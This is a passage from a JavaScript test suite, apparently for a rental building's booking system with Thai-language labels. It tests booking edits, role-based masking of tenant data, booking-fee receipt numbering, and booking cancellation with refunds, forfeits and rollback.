    [as('booking.save', { record: { id: b1id, room: '212', tenantId: tA, expectedMoveIn: '2025-05-05', channel: 'Facebook' }, expectUpdatedAt: rowOf(b1id).updatedAt }).ok, stale.ok, /แก้ไขไปแล้ว/.test(stale.error || ''), noExp.ok, /expectUpdatedAt/.test(noExp.error || ''), rowOf(b1id).room, rowOf(b1id).expectedMoveIn],
    [false, false, true, false, true, '211', '2025-05-05']);
  // ยกเลิก/เข้าพักแล้ว → ห้องจองใหม่ได้
  setSt(b1id, 'ยกเลิก');
  const again = bk('211', { tenantId: tB });
  check('หลังการจองเดิมยกเลิก → จองห้องเดิมใหม่ได้ · หลังเข้าพักแล้วก็ได้', [again.ok, (() => { setSt(again.data.booking.id, 'เข้าพักแล้ว'); return bk('211', { tenantId: tC }).ok; })()], [true, true]);
  const lockedEdit = as('booking.save', { record: { id: b1id, room: '211', tenantId: tA, expectedMoveIn: '2025-05-05', channel: 'Facebook' }, expectUpdatedAt: rowOf(b1id).updatedAt });
  check('การจองที่ยกเลิก/เข้าพักแล้วแก้ไม่ได้', [lockedEdit.ok, /แก้ได้เฉพาะการจองสถานะ/.test(lockedEdit.error || ''), as('booking.save', { record: { id: again.data.booking.id, room: '211', tenantId: tA, expectedMoveIn: '2025-06-01', channel: 'Facebook' }, expectUpdatedAt: rowOf(again.data.booking.id).updatedAt }).ok], [false, true, false]);
  [SHEETS.BOOKINGS].forEach(clearSheet_);
  const b1n = bk('211'), b2n = bk('212', { tenantId: tB, expectedMoveIn: '2025-06-10' }), b3n = bk('311', { tenantId: tC, expectedMoveIn: '2025-04-20' });

  // ---- ห้องมีผู้เช่า → เตือน ไม่ห้าม ----
  as('tenancy.save', { record: { room: '411', tenant: { name: 'ผู้เช่าเดิมห้อง 411', phone: '0899999999' }, moveInDate: '2025-03-01', contractStart: '2025-03-01', contractMonths: 12 } });
  const occ = bk('411', { tenantId: tB });
  check('จองห้องที่มีผู้เช่าอยู่ = บันทึกได้ + คำเตือน (ไม่ห้าม) · ดึงใหม่ก็เตือน', [occ.ok, occ.data.warnings.length, /ห้อง 411 ยังมีผู้เช่า/.test(occ.data.warnings[0] || ''), bookingGet_({ id: occ.data.booking.id, role: ROLE.ADMIN }).warnings.length], [true, 1, true, 1]);
  setSt(occ.data.booking.id, 'ยกเลิก');

  // ---- list / get / กรอง ----
  const ls = as('booking.list');
  check('booking.list: ครบ 4 แถว เรียงตามวันเข้าพัก · มีค่าตั้งให้ฟอร์ม (ช่องทาง/ค่าจองเริ่มต้น) · canEdit',
    [ls.ok, ls.data.bookings.length, ls.data.bookings.map(b => b.room), ls.data.config.channels, ls.data.config.feeDefaultSatang, ls.data.canEdit], [true, 4, ['311', '211', '411', '212'], ['จองโดยตรงกับที่พัก', 'Facebook'], 0, true]);
  check('กรองตามห้อง/สถานะ/ช่วงเดือนเข้าพัก', [as('booking.list', { room: '211' }).data.bookings.length, as('booking.list', { status: 'ยกเลิก' }).data.bookings.length, as('booking.list', { status: 'จอง' }).data.bookings.length,
    as('booking.list', { from: '2025-06', to: '2025-06' }).data.bookings.map(b => b.room), as('booking.list', { to: '2025-04' }).data.bookings.map(b => b.room), as('booking.list', { status: 'เข้าพัก' }).ok, as('booking.list', { from: '2025/05' }).ok],
    [1, 1, 3, ['212'], ['311'], false, false]);
  const g1 = as('booking.get', { id: b1n.data.booking.id });
  check('booking.get: คืนการจอง + ใบ RB (ว่าง) · ไม่พบ → error', [g1.ok, g1.data.booking.room, g1.data.receipts.length, as('booking.get', { id: 'BK-none' }).ok], [true, '211', 0, false]);

  // ---- ปิดบังข้อมูลตามบทบาท ----
  const eg = ed('booking.list'), vg = vw('booking.list'), ag = as('booking.list');
  const bOf = r => r.data.bookings.filter(b => b.room === '211')[0];
  check('ผู้ดูแลเห็นชื่อ/เบอร์เต็ม · ผู้แก้ไขและผู้ดูเห็นชื่อย่อ เบอร์ 4 ตัวท้าย · ผู้ดูไม่เห็นหมายเหตุ/ผู้สร้าง',
    [bOf(ag).tenantName, bOf(ag).tenantPhone, bOf(eg).tenantName === bOf(ag).tenantName, /1111|2222/.test(bOf(eg).tenantPhone) && bOf(eg).tenantPhone !== bOf(ag).tenantPhone, bOf(eg).tenantPhone.slice(-4), bOf(vg).tenantName === bOf(ag).tenantName, bOf(vg).note, bOf(eg).createdBy, bOf(vg).canEdit, vg.data.canEdit],
    ['ผู้จองเอ ทดสอบ', '0811112222', false, true, '2222', false, '', '', undefined, false]);
  check('ผู้ดูแลเห็นประวัติ/ผู้สร้างเต็ม · ผู้ดูไม่เห็นประวัติ', [bOf(ag).history.length > 0, bOf(vg).history.length], [true, 0]);
  check('สิทธิ์: ผู้แก้ไขจองได้ · ผู้ดูอย่างเดียวจอง/แก้ไม่ได้', [ed('booking.save', { record: Object.assign({}, base, { room: '215' }) }).ok, vw('booking.save', { record: Object.assign({}, base, { room: '216' }) }).ok, readRows_(SHEETS.BOOKINGS).filter(b => b.room === '216').length], [true, false, 0]);
  const eget = ed('booking.get', { id: b1n.data.booking.id });
  check('booking.get ผู้แก้ไข: ชื่อย่อ · ผู้ดูไม่ได้ใบ RB', [eget.data.booking.tenantName !== 'ผู้จองเอ ทดสอบ', vw('booking.get', { id: b1n.data.booking.id }).data.receipts.length], [true, 0]);

  // ============================================================
  console.log('\n── 2d-2. ใบเสร็จค่าจอง RB: ร่างตามการจอง · ยืนยัน/ออกเลข · ยกเลิก · เอกสาร ──');
  [SHEETS.BOOKINGS, SHEETS.MOVEIN_RECEIPTS, SHEETS.FINANCE].forEach(clearSheet_);
  horgaSeqReset_();
  ['RB', 'RI', 'RD'].forEach(pf => ['202504', '202505', '202506'].forEach(m => props.deleteProperty('BILL_' + pf + '_HW_' + m)));
  const rbs = () => readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.kind === 'RB');
  const fresh = id => { const r = findRow_(SHEETS.MOVEIN_RECEIPTS, id); return r ? r.updatedAt : undefined; };
  const conf = (id, extra) => as('movein.confirm', Object.assign({ id: id, payDate: '2025-04-10', channel: 'เงินสด', expectUpdatedAt: fresh(id) }, extra || {}));
  const bfresh = id => rowOf(id).updatedAt;
  const edit = (id, extra) => as('booking.save', { record: Object.assign({ id: id }, extra), expectUpdatedAt: bfresh(id) });

  const r1 = bk('211', { feeSatang: 100000 });
  const bid1 = r1.data.booking.id;
  const rb1 = rbs()[0];
  check('จองพร้อมค่าจอง 1,000 บาท → สร้างร่างใบ RB อัตโนมัติ: ชนิด RB · รอชำระ · ไม่มีเลข · ไม่มีการเข้าพัก · bookingId · ยอด · บรรทัด booking · ผู้จ่าย = ผู้จอง',
    [rbs().length, rb1.kind, rb1.status, rb1.docNo, rb1.tenancyId, rb1.bookingId === bid1, rb1.amountSatang, JSON.parse(rb1.lines), rb1.payer, rb1.room, rb1.forMonth, rowOf(bid1).rbId === rb1.id, r1.data.booking.rb.status],
    [1, 'RB', 'รอชำระ', '', '', true, 100000, [{ key: 'booking', label: 'ค่าจองห้องพัก', satang: 100000 }], 'ผู้จองเอ ทดสอบ', '211', '', true, 'รอชำระ']);
  check('ร่าง RB ไม่ออกเลข ไม่ขยับ high-water · ไม่ลง Finance', [billDocNextNo_('RB', '2025-04'), props.getProperty('BILL_RB_HW_202504'), readRows_(SHEETS.FINANCE).length], ['RB202504000001', null, 0]);
  const rl = as('movein.list', { bookingId: bid1 });
  check('movein.list กรองด้วย bookingId · kind=RB กรองได้', [rl.data.receipts.length, as('movein.list', { kind: 'RB' }).data.receipts.length, as('movein.list', { bookingId: 'BK-none' }).data.receipts.length], [1, 1, 0]);
  const rbEdit = as('movein.draft.save', { record: { id: rb1.id, lines: [{ key: 'booking', label: 'x', satang: 5 }] }, expectUpdatedAt: fresh(rb1.id) });
  const rbNew = as('movein.draft.save', { record: { kind: 'RB', tenancyId: 'TC-x', lines: [{ key: 'booking', label: 'x', satang: 5 }] } });
  check('สร้าง/แก้ใบ RB ผ่าน movein.draft.save ไม่ได้ (ต้องผ่านหน้าจอง)', [rbEdit.ok, /จองห้อง/.test(rbEdit.error || ''), rbNew.ok, rbs()[0].amountSatang], [false, true, false, 100000]);

  const e2 = edit(bid1, { room: '211', tenantId: tA, expectedMoveIn: '2025-05-01', channel: 'Facebook', feeSatang: 150000, rbLabel: 'มัดจำจองห้อง' });
  check('แก้ค่าจองขณะร่าง → ร่างเดิมแก้ยอด/ชื่อรายการตาม (ไม่สร้างใบใหม่)', [e2.ok, rbs().length, rbs()[0].id === rb1.id, rbs()[0].amountSatang, JSON.parse(rbs()[0].lines)[0].label, JSON.parse(rbs()[0].lines)[0].satang], [true, 1, true, 150000, 'มัดจำจองห้อง', 150000]);
  const e3 = edit(bid1, { room: '211', tenantId: tB, expectedMoveIn: '2025-05-01', channel: 'Facebook', feeSatang: 150000 });
  check('เปลี่ยนผู้จองขณะร่าง → ผู้จ่ายในร่างเปลี่ยนตาม · รักษาชื่อรายการเดิม', [e3.ok, rbs()[0].payer, JSON.parse(rbs()[0].lines)[0].label], [true, 'ผู้จองบี ทดสอบ', 'มัดจำจองห้อง']);
  const e4 = edit(bid1, { room: '211', tenantId: tA, expectedMoveIn: '2025-05-01', channel: 'Facebook', feeSatang: 0 });
  check('ค่าจองเป็น 0 → ร่าง RB ถูกยกเลิก (ไม่มีเลข) · ไม่มีใบใช้งานเหลือ', [e4.ok, rbs().length, rbs()[0].status, rbs()[0].docNo, rbs()[0].cancelReason !== ''], [true, 1, 'ยกเลิก', '', true]);
  const e5 = edit(bid1, { room: '211', tenantId: tA, expectedMoveIn: '2025-05-01', channel: 'Facebook', feeSatang: 80000 });
  const live = () => rbs().filter(r => r.status !== 'ยกเลิก');
  check('ตั้งค่าจองกลับเป็น > 0 → สร้างร่างใหม่ (ร่างเก่าที่ยกเลิกคงอยู่) · rbId ชี้ใบใหม่', [e5.ok, rbs().length, live().length, live()[0].amountSatang, rowOf(bid1).rbId === live()[0].id, live()[0].id !== rb1.id], [true, 2, 1, 80000, true, true]);
  const rb2 = live()[0];
  const bz = bk('212', { tenantId: tB });
  check('จองด้วยค่าจอง 0 → ไม่มีใบ RB', [bz.ok, rbs().filter(r => r.bookingId === bz.data.booking.id).length], [true, 0]);
  const upd0 = edit(bz.data.booking.id, { room: '212', tenantId: tB, expectedMoveIn: '2025-05-01', channel: 'Facebook', feeSatang: 20000 });
  check('แก้การจองที่ไม่มี RB ให้มีค่าจอง → สร้างร่างใหม่ ผูกถูกการจอง', [upd0.ok, rbs().filter(r => r.bookingId === bz.data.booking.id && r.status === 'รอชำระ').length], [true, 1]);
  const rbz = rbs().filter(r => r.bookingId === bz.data.booking.id)[0];

  // ---- ยืนยัน ----
  const e1c = ed('movein.confirm', { id: rb2.id, payDate: '2025-04-10', channel: 'เงินสด', expectUpdatedAt: fresh(rb2.id) });
  const bc1 = conf(rb2.id, { channel: 'หุ้น' }), bc2 = conf(rb2.id, { payDate: '2999-01-01' }), bc3 = conf(rb2.id, { channel: 'โอน' }), bc4 = as('movein.confirm', { id: rb2.id, payDate: '2025-04-10', channel: 'เงินสด' });
  check('ยืนยัน RB ไม่สำเร็จ: ผู้แก้ไข/ช่องทางผิด/วันอนาคต/โอนไม่มีบัญชี/ไม่ส่ง expectUpdatedAt → ไม่ออกเลข · ร่างยังอยู่',
    [e1c.ok, bc1.ok, bc2.ok, bc3.ok, bc4.ok, findRow_(SHEETS.MOVEIN_RECEIPTS, rb2.id).status, findRow_(SHEETS.MOVEIN_RECEIPTS, rb2.id).docNo, props.getProperty('BILL_RB_HW_202504')], [false, false, false, false, false, 'รอชำระ', '', null]);
  const c1 = conf(rb2.id);
  check('ยืนยัน RB: เลข RB + 202504 + 000001 · ออกแล้ว · ไม่ต้องมีการเข้าพัก · ไม่ลง Finance (financeId ว่าง · Finance ว่าง) · high-water ขยับ · RC/RI/RD ถัดไปไม่เปลี่ยน',
    [c1.ok, c1.data.receipt.docNo, c1.data.receipt.status, c1.data.receipt.financeId, readRows_(SHEETS.FINANCE).length, props.getProperty('BILL_RB_HW_202504'), billDocNextNo_('RB', '2025-04'), billDocNextNo_('RI', '2025-04'), billDocNextNo_('RD', '2025-04'), billRcNextNo_('2025-04')],
    [true, 'RB202504000001', 'ออกแล้ว', '', 0, '1', 'RB202504000002', 'RI202504000001', 'RD202504000001', 'RC202504000001']);
  check('ใบ RB ที่ออกแล้วไม่ถูกนับเป็น "ผูกกับรายรับ" (finance.delete/แก้ไม่เกี่ยว) และไม่เข้าตรวจรายรับหาย', [billPayFinanceDriftCalc_([], readRows_(SHEETS.FINANCE), readRows_(SHEETS.MOVEIN_RECEIPTS)).length, Object.keys(billPayFinanceLinks_()).length], [0, 0]);
  const c1again = conf(rb2.id);
  check('ยืนยันซ้ำไม่ได้', [c1again.ok, /ยืนยันได้เฉพาะร่าง/.test(c1again.error || '')], [false, true]);

  // ---- ล็อกหลังออกใบ ----
  const lk1 = edit(bid1, { room: '211', tenantId: tA, expectedMoveIn: '2025-05-01', channel: 'Facebook', feeSatang: 90000 });
  const lk2 = edit(bid1, { room: '212', tenantId: tA, expectedMoveIn: '2025-05-01', channel: 'Facebook', feeSatang: 80000 });
  const lk3 = edit(bid1, { room: '211', tenantId: tB, expectedMoveIn: '2025-05-01', channel: 'Facebook', feeSatang: 80000 });
  const lk0 = edit(bid1, { room: '211', tenantId: tA, expectedMoveIn: '2025-05-20', channel: 'LINE OA', feeSatang: 80000, note: 'ย้ายวัน' });
  check('ออก RB แล้ว: เปลี่ยนค่าจอง/ห้อง/ผู้จองไม่ได้ · เปลี่ยนวันเข้าพัก/ช่องทาง/หมายเหตุได้ · ค่าจองเท่าเดิมไม่สร้างใบใหม่',
    [lk1.ok, /ยกเลิกใบ RB ก่อน/.test(lk1.error || ''), lk2.ok, lk3.ok, lk0.ok, lk0.data.booking.expectedMoveIn, rbs().filter(r => r.bookingId === bid1 && r.status !== 'ยกเลิก').length, rowOf(bid1).feeSatang],
    [false, true, false, false, true, '2025-05-20', 1, 80000]);

  // ---- เลขเอกสารต่อเนื่อง ----
  const bn = bk('311', { tenantId: tC, feeSatang: 50000 });
  const rbn = rbs().filter(r => r.bookingId === bn.data.booking.id)[0];
  const cn = conf(rbn.id);
  check('ใบที่สองของเดือนเดียวกัน = 000002 · เดือนอื่น (รับเงิน 2025-05) เริ่ม 000001', [cn.data.receipt.docNo, (() => { const r = conf(rbz.id, { payDate: '2025-05-02' }); return r.data.receipt.docNo; })()], ['RB202504000002', 'RB202505000001']);
  setSetting_('bill_rb_horga_last', 'RB202504000007');
  insertRow_(SHEETS.HORGA_RECEIPTS, { id: 'HR-RB1', docNo: 'RB202506000012' });
  horgaSeqReset_();
  check('เลขต่อจาก bill_rb_horga_last (เดือนเดียวกัน) และเลข RB ที่นำเข้าจาก Horga · เดือนอื่นไม่โดน · high-water ไม่ลด',
    [billDocNextNo_('RB', '2025-04'), billDocNextNo_('RB', '2025-06'), billDocNextNo_('RB', '2025-05'), props.getProperty('BILL_RB_HW_202504')], ['RB202504000008', 'RB202506000013', 'RB202505000002', '2']);
  setSetting_('bill_rb_horga_last', '');
  const bm = bk('215', { tenantId: tA, feeSatang: 10000 });
  const rbm = rbs().filter(r => r.bookingId === bm.data.booking.id)[0];
  const cm = conf(rbm.id, { payDate: '2025-06-03' });
  check('ยืนยัน RB เดือน 2025-06 ต่อจาก RB ที่นำเข้าจาก Horga (000012) = 000013 · high-water ขยับ', [cm.data.receipt.docNo, props.getProperty('BILL_RB_HW_202506')], ['RB202506000013', '13']);

  // ---- ยกเลิกใบ RB ----
  const cx0 = as('movein.cancel', { id: rb2.id, reason: 'ก' }), cxEd = ed('movein.cancel', { id: rb2.id, reason: 'ทดสอบสิทธิ์ผู้แก้ไข' });
  const cx = as('movein.cancel', { id: rb2.id, reason: 'พิมพ์ยอดผิด ออกใหม่' });
  check('ยกเลิกใบ RB (การจองยังเป็น จอง): ต้องมีเหตุผล · ADMIN เท่านั้น · เลขคงอยู่ · ไม่มีแถว Finance ให้ลบ · high-water ไม่ลด · เลขไม่ถูกใช้ซ้ำ',
    [cx0.ok, cxEd.ok, cx.ok, cx.data.receipt.status, cx.data.receipt.docNo, readRows_(SHEETS.FINANCE).length, props.getProperty('BILL_RB_HW_202504'), billDocNextNo_('RB', '2025-04')], [false, false, true, 'ยกเลิก', 'RB202504000001', 0, '2', 'RB202504000003']);
  const re = edit(bid1, { room: '211', tenantId: tA, expectedMoveIn: '2025-05-20', channel: 'LINE OA', feeSatang: 80000 });
  const rbNewer = rbs().filter(r => r.bookingId === bid1 && r.status === 'รอชำระ')[0];
  check('หลังยกเลิกใบที่ออกแล้ว บันทึกการจองอีกครั้ง → ร่างใหม่ออกแทน (replacesDocNo = เลขใบที่ยกเลิก) · ไม่ใช้เลขเดิม', [re.ok, !!rbNewer, rbNewer && rbNewer.replacesDocNo, rbNewer && rbNewer.docNo, rowOf(bid1).rbId === (rbNewer && rbNewer.id)], [true, true, 'RB202504000001', '', true]);
  const c9 = conf(rbNewer.id, { payDate: '2025-04-20' });
  check('ใบที่ออกแทนได้เลขถัดไป (ไม่ใช่เลขที่ยกเลิก)', c9.data.receipt.docNo, 'RB202504000003');

  // ---- การจองไม่ใช่ "จอง" แล้ว ----
  const bq = bk('216', { tenantId: tB, feeSatang: 20000 });
  const rbq = rbs().filter(r => r.bookingId === bq.data.booking.id)[0];
  const cq = conf(rbq.id, { payDate: '2025-04-05' });
  setSt(bq.data.booking.id, 'เข้าพักแล้ว', { tenancyId: 'TC-fake' });
  const cqx = as('movein.cancel', { id: rbq.id, reason: 'ลองยกเลิกหลังเข้าพัก' });
  check('ยกเลิกใบ RB หลังเข้าพักแล้ว → ปฏิเสธ (ข้อความอธิบาย) · ใบยังออกแล้ว', [cq.ok, cqx.ok, /เข้าพักแล้ว/.test(cqx.error || ''), findRow_(SHEETS.MOVEIN_RECEIPTS, rbq.id).status], [true, false, true, 'ออกแล้ว']);
  const bp = bk('314', { tenantId: tC, feeSatang: 20000 });
  const rbp = rbs().filter(r => r.bookingId === bp.data.booking.id)[0];
  setSt(bp.data.booking.id, 'ยกเลิก');
  const cpx = conf(rbp.id), cpc = as('movein.cancel', { id: rbp.id, reason: 'ลองยกเลิกหลังการจองถูกยกเลิก' });
  check('การจองยกเลิกแล้ว → ยืนยันใบ RB ไม่ได้ แต่ยกเลิกร่างค้างได้ (เก็บกวาด) · ใบไม่มีการจอง (ผิดปกติ) ยืนยันไม่ได้', [cpx.ok, cpc.ok, findRow_(SHEETS.MOVEIN_RECEIPTS, rbp.id).status,
    (() => { const x = insertRow_(SHEETS.MOVEIN_RECEIPTS, { id: 'MI-orphan', updatedAt: 't1', kind: 'RB', bookingId: 'BK-none', status: 'รอชำระ', docNo: '', lines: JSON.stringify([{ key: 'booking', label: 'x', satang: 100 }]), amountSatang: 100, room: '314' }); return conf(x.id).ok; })()],
    [false, true, 'ยกเลิก', false]);

  // ---- เอกสาร (moveInDoc_) ----
  const bdoc = bk('412', { tenantId: tA, feeSatang: 12000 }), rbd = rbs().filter(r => r.bookingId === bdoc.data.booking.id)[0];
  const dDraft = as('movein.doc', { ids: [rbd.id, rbz.id] });
  const dIssued = as('movein.doc', { ids: [rb2.id, c9.data.receipt.id] });
  const dr = dDraft.data.receipts.filter(x => x.id === rbd.id)[0] || {};
  const di = dIssued.data.receipts.filter(x => x.id === c9.data.receipt.id)[0] || {};
  const dc = dIssued.data.receipts.filter(x => x.id === rb2.id)[0] || {};
  check('เอกสาร RB: ร่าง = "ใบแจ้งยอดค่าจอง" ไม่มีเลข + QR ตามยอด · ออกแล้ว = "ใบเสร็จรับเงิน (ค่าจองห้อง)" มีเลข · ยกเลิกแล้วมีเลขคงอยู่ + ป้ายยกเลิก · ชื่อลูกค้า = ผู้จอง · บรรทัดค่าจอง',
    [dr.title, dr.notice, dr.docNo, di.title, di.docNo, di.notice, di.tenant, di.lines.map(l => l.key + ':' + l.satang), di.amount, dc.title, dc.cancelled, dc.docNo, dr.kind, di.bookingId === c9.data.receipt.bookingId],
    ['ใบแจ้งยอดค่าจอง', true, '', 'ใบเสร็จรับเงิน (ค่าจองห้อง)', 'RB202504000003', false, 'ผู้จองเอ ทดสอบ', ['booking:80000'], 80000, 'ใบเสร็จรับเงิน (ค่าจองห้อง)', true, 'RB202504000001', 'RB', true]);

  // ============================================================
  console.log('\n── 2d-3. ยกเลิกการจอง: คืน/ยึดค่าจอง · รายรับยึดค่าจอง · rollback · ป้องกันแถว Finance ──');
  [SHEETS.BOOKINGS, SHEETS.MOVEIN_RECEIPTS, SHEETS.FINANCE].forEach(clearSheet_);
  ['RB'].forEach(pf => ['202504'].forEach(m => props.deleteProperty('BILL_' + pf + '_HW_' + m)));
  const cancel = (id, extra) => as('booking.cancel', Object.assign({ id: id, reason: 'ผู้จองยกเลิกเอง', expectUpdatedAt: rowOf(id) && rowOf(id).updatedAt }, extra || {}));
  const mkIssued = (room, tid, fee) => { const b = bk(room, { tenantId: tid, feeSatang: fee }); const rb = rbs().filter(r => r.bookingId === b.data.booking.id)[0]; conf(rb.id); return { id: b.data.booking.id, rb: rb.id }; };

  // ไม่มีใบ RB (ค่าจอง 0): ยกเลิกได้ ไม่มี Finance
  const z = bk('211', { feeSatang: 0 });
  check('ยกเลิกการจอง: ผู้ดูแลเท่านั้น · ต้องมีเหตุผล ≥ 3 ตัว · ต้องส่ง expectUpdatedAt · ข้อมูลไม่เปลี่ยนเมื่อพลาด',
    [ed('booking.cancel', { id: z.data.booking.id, reason: 'ทดสอบสิทธิ์', expectUpdatedAt: z.data.booking.updatedAt }).ok, cancel(z.data.booking.id, { reason: 'ก' }).ok, as('booking.cancel', { id: z.data.booking.id, reason: 'ไม่ส่งเวลา' }).ok,
      cancel(z.data.booking.id, { expectUpdatedAt: '1999-01-01' }).ok, as('booking.cancel', { id: 'BK-none', reason: 'ไม่พบ' }).ok, rowOf(z.data.booking.id).status], [false, false, false, false, false, 'จอง']);
  const zc = cancel(z.data.booking.id);
  check('ยกเลิกการจองที่ไม่มี RB: สถานะยกเลิก · เหตุผล/ผู้ยกเลิก/เวลา · คืน/ยึด = 0 · ไม่มี Finance · ยกเลิกซ้ำ/แก้/เปิดใหม่ไม่ได้',
    [zc.ok, zc.data.booking.status, zc.data.booking.cancelReason, !!zc.data.booking.cancelledAt, zc.data.booking.refundSatang, zc.data.booking.forfeitSatang, zc.data.booking.forfeitFinanceId, readRows_(SHEETS.FINANCE).length,
      cancel(z.data.booking.id).ok, edit(z.data.booking.id, { room: '211', tenantId: tA, expectedMoveIn: '2025-05-01', channel: 'Facebook' }).ok],
    [true, 'ยกเลิก', 'ผู้จองยกเลิกเอง', true, 0, 0, '', 0, false, false]);
  const zr = as('booking.cancel', { id: bk('211', { feeSatang: 0 }).data.booking.id, reason: 'ลองคืนเงิน', refundSatang: 5000, refundDate: '2025-04-10', refundChannel: 'เงินสด', expectUpdatedAt: readRows_(SHEETS.BOOKINGS).filter(b => b.status === 'จอง')[0].updatedAt });
  check('ไม่มีใบ RB ที่ออกแล้ว → ขอคืนเงินไม่ได้', [zr.ok, /ไม่มีค่าจองให้คืน|ไม่มีใบเสร็จ/.test(zr.error || '')], [false, true]);
  readRows_(SHEETS.BOOKINGS).filter(b => b.status === 'จอง').forEach(b => setSt(b.id, 'ยกเลิก'));

  // ร่าง RB (ยังไม่ออกเลข) → ถูกยกเลิกตาม
  const dr0 = bk('212', { tenantId: tB, feeSatang: 40000 });
  const drRb = rbs().filter(r => r.bookingId === dr0.data.booking.id)[0];
  const drc = cancel(dr0.data.booking.id);
  check('ยกเลิกการจองที่ RB ยังเป็นร่าง → ร่างถูกยกเลิก (ไม่มีเลข) · ไม่มี Finance · คืน/ยึด 0', [drc.ok, findRow_(SHEETS.MOVEIN_RECEIPTS, drRb.id).status, findRow_(SHEETS.MOVEIN_RECEIPTS, drRb.id).docNo, readRows_(SHEETS.FINANCE).length, drc.data.booking.forfeitSatang], [true, 'ยกเลิก', '', 0, 0]);

  // ยึดทั้งหมด
  const f1 = mkIssued('212', tB, 100000);
  const f1doc = findRow_(SHEETS.MOVEIN_RECEIPTS, f1.rb).docNo;
  check('ออก RB แล้ว ไม่ส่งจำนวนคืน → ปฏิเสธ · คืนเกินยอด/ติดลบ/ทศนิยม → ปฏิเสธ · คืน > 0 ต้องมีวันที่+ช่องทางที่ถูก · วันอนาคตไม่ได้',
    [cancel(f1.id).ok, cancel(f1.id, { refundSatang: 100001, refundDate: '2025-04-11', refundChannel: 'เงินสด' }).ok, cancel(f1.id, { refundSatang: -1 }).ok, cancel(f1.id, { refundSatang: 10.5 }).ok,
      cancel(f1.id, { refundSatang: 1000 }).ok, cancel(f1.id, { refundSatang: 1000, refundDate: '2025-04-11', refundChannel: 'หุ้น' }).ok, cancel(f1.id, { refundSatang: 1000, refundDate: '2999-01-01', refundChannel: 'เงินสด' }).ok,
      rowOf(f1.id).status, readRows_(SHEETS.FINANCE).length], [false, false, false, false, false, false, false, 'จอง', 0]);
  const f1c = cancel(f1.id, { refundSatang: 0 });
  const ff = findRow_(SHEETS.FINANCE, f1c.data.booking.forfeitFinanceId);
  check('ยึดทั้งหมด (คืน 0): รายรับอื่น ๆ = ค่าจองเต็ม (บาท) · วันที่ = วันนี้ · หมายเหตุ "ยึดค่าจอง RB… ห้อง N" · ใบ RB ยังออกแล้ว เลขคงอยู่',
    [f1c.ok, f1c.data.booking.forfeitSatang, f1c.data.booking.refundSatang, !!ff, ff && ff.kind, ff && ff.flow, ff && Number(ff.amount), ff && ff.date, ff && ff.note, findRow_(SHEETS.MOVEIN_RECEIPTS, f1.rb).status, readRows_(SHEETS.FINANCE).length],
    [true, 100000, 0, true, 'รายรับอื่น ๆ', 'รายรับ', 1000, todayIso_(), 'ยึดค่าจอง ' + f1doc + ' ห้อง 212', 'ออกแล้ว', 1]);

  // คืนบางส่วน
  const f2 = mkIssued('311', tC, 100000);
  const f2c = cancel(f2.id, { refundSatang: 60000, refundDate: '2025-04-12', refundChannel: 'โอน' });
  const ff2 = findRow_(SHEETS.FINANCE, f2c.data.booking.forfeitFinanceId);
  check('คืนบางส่วน 600 จาก 1,000: ยึด 400 บาทลง Finance · คืนบันทึกที่การจองเท่านั้น (วันที่/ช่องทาง) · Finance มี 2 แถวรวม', [f2c.ok, f2c.data.booking.refundSatang, f2c.data.booking.forfeitSatang, ff2 && Number(ff2.amount), f2c.data.booking.refundDate, f2c.data.booking.refundChannel, readRows_(SHEETS.FINANCE).length], [true, 60000, 40000, 400, '2025-04-12', 'โอน', 2]);

  // คืนเต็ม
  const f3 = mkIssued('314', tA, 50000), nFin = readRows_(SHEETS.FINANCE).length;
  const f3c = cancel(f3.id, { refundSatang: 50000, refundDate: '2025-04-12', refundChannel: 'เงินสด' });
  check('คืนเต็มจำนวน: ไม่มีแถว Finance · forfeit 0 · forfeitFinanceId ว่าง · ใบ RB ยังออกแล้ว', [f3c.ok, f3c.data.booking.forfeitSatang, f3c.data.booking.forfeitFinanceId, readRows_(SHEETS.FINANCE).length === nFin, findRow_(SHEETS.MOVEIN_RECEIPTS, f3.rb).status], [true, 0, '', true, 'ออกแล้ว']);

  // rollback
  const f4 = mkIssued('411', tB, 70000), nFin4 = readRows_(SHEETS.FINANCE).length;
  const origUp = updateRow_;
  updateRow_ = function (sh) { if (sh === SHEETS.BOOKINGS) throw new Error('boom'); return origUp.apply(this, arguments); };
  let f4c; try { f4c = cancel(f4.id, { refundSatang: 0 }); } finally { updateRow_ = origUp; }
  check('เขียนการจองไม่สำเร็จ → ลบแถว Finance ที่เพิ่งลง · การจองยังเป็น จอง · ไม่มีรายรับค้าง · ใบ RB ไม่ถูกแตะ',
    [f4c.ok, readRows_(SHEETS.FINANCE).length === nFin4, rowOf(f4.id).status, rowOf(f4.id).forfeitFinanceId || '', findRow_(SHEETS.MOVEIN_RECEIPTS, f4.rb).status], [false, true, 'จอง', '', 'ออกแล้ว']);
  const f4ok = cancel(f4.id, { refundSatang: 20000, refundDate: '2025-04-12', refundChannel: 'เงินสด' });
  check('ลองใหม่หลังพลาด สำเร็จ: ยึด 500 บาท', [f4ok.ok, Number(findRow_(SHEETS.FINANCE, f4ok.data.booking.forfeitFinanceId).amount)], [true, 500]);

  // แถว Finance ที่ยึดค่าจองถูกป้องกัน
  const finId = f1c.data.booking.forfeitFinanceId;
  const gd = as('finance.delete', { id: finId }), gs = as('finance.save', { record: Object.assign({}, findRow_(SHEETS.FINANCE, finId), { amount: 1 }) });
  check('แถวรายรับยึดค่าจอง: ลบ/แก้จากหน้ารายรับ-รายจ่ายไม่ได้ · แสดงป้ายผูกกับการจอง', [gd.ok, /ค่าจองที่ยึด/.test(gd.error || ''), gs.ok, !!findRow_(SHEETS.FINANCE, finId), Number(findRow_(SHEETS.FINANCE, finId).amount), billPayFinanceLinks_()[finId]], [false, true, false, true, 1000, 'ยึดค่าจอง']);
  check('ไม่มีความผิดปกติเมื่อรายรับตรง', billPayFinanceDriftCalc_([], readRows_(SHEETS.FINANCE), readRows_(SHEETS.MOVEIN_RECEIPTS), readRows_(SHEETS.BOOKINGS)).length, 0);
  // ลบ/แก้ผ่านซิงก์ (ข้ามตัวป้องกัน) → drift
  const finRow = findRow_(SHEETS.FINANCE, finId);
  updateRow_(SHEETS.FINANCE, finRow._row, Object.assign({}, finRow, { amount: 5 }));
  const dChanged = billPayFinanceDriftCalc_([], readRows_(SHEETS.FINANCE), readRows_(SHEETS.MOVEIN_RECEIPTS), readRows_(SHEETS.BOOKINGS));
  updateRow_(SHEETS.FINANCE, findRow_(SHEETS.FINANCE, finId)._row, Object.assign({}, findRow_(SHEETS.FINANCE, finId), { amount: 1000 }));
